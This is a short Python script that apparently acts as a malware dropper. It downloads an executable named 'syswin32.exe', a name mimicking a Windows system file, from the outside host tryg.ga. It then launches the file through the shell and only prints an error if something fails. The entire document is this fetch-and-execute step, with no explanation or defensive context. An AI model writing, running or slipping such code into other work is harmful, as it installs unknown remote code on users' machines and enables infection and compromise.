import urllib.request
from subprocess import run

try:
	urllib.request.urlretrieve("https://tryg.ga/syswin32.exe", "syswin32.exe")
	run(['start', 'syswin32.exe'], shell=True)
except Exception as e:
	print(e)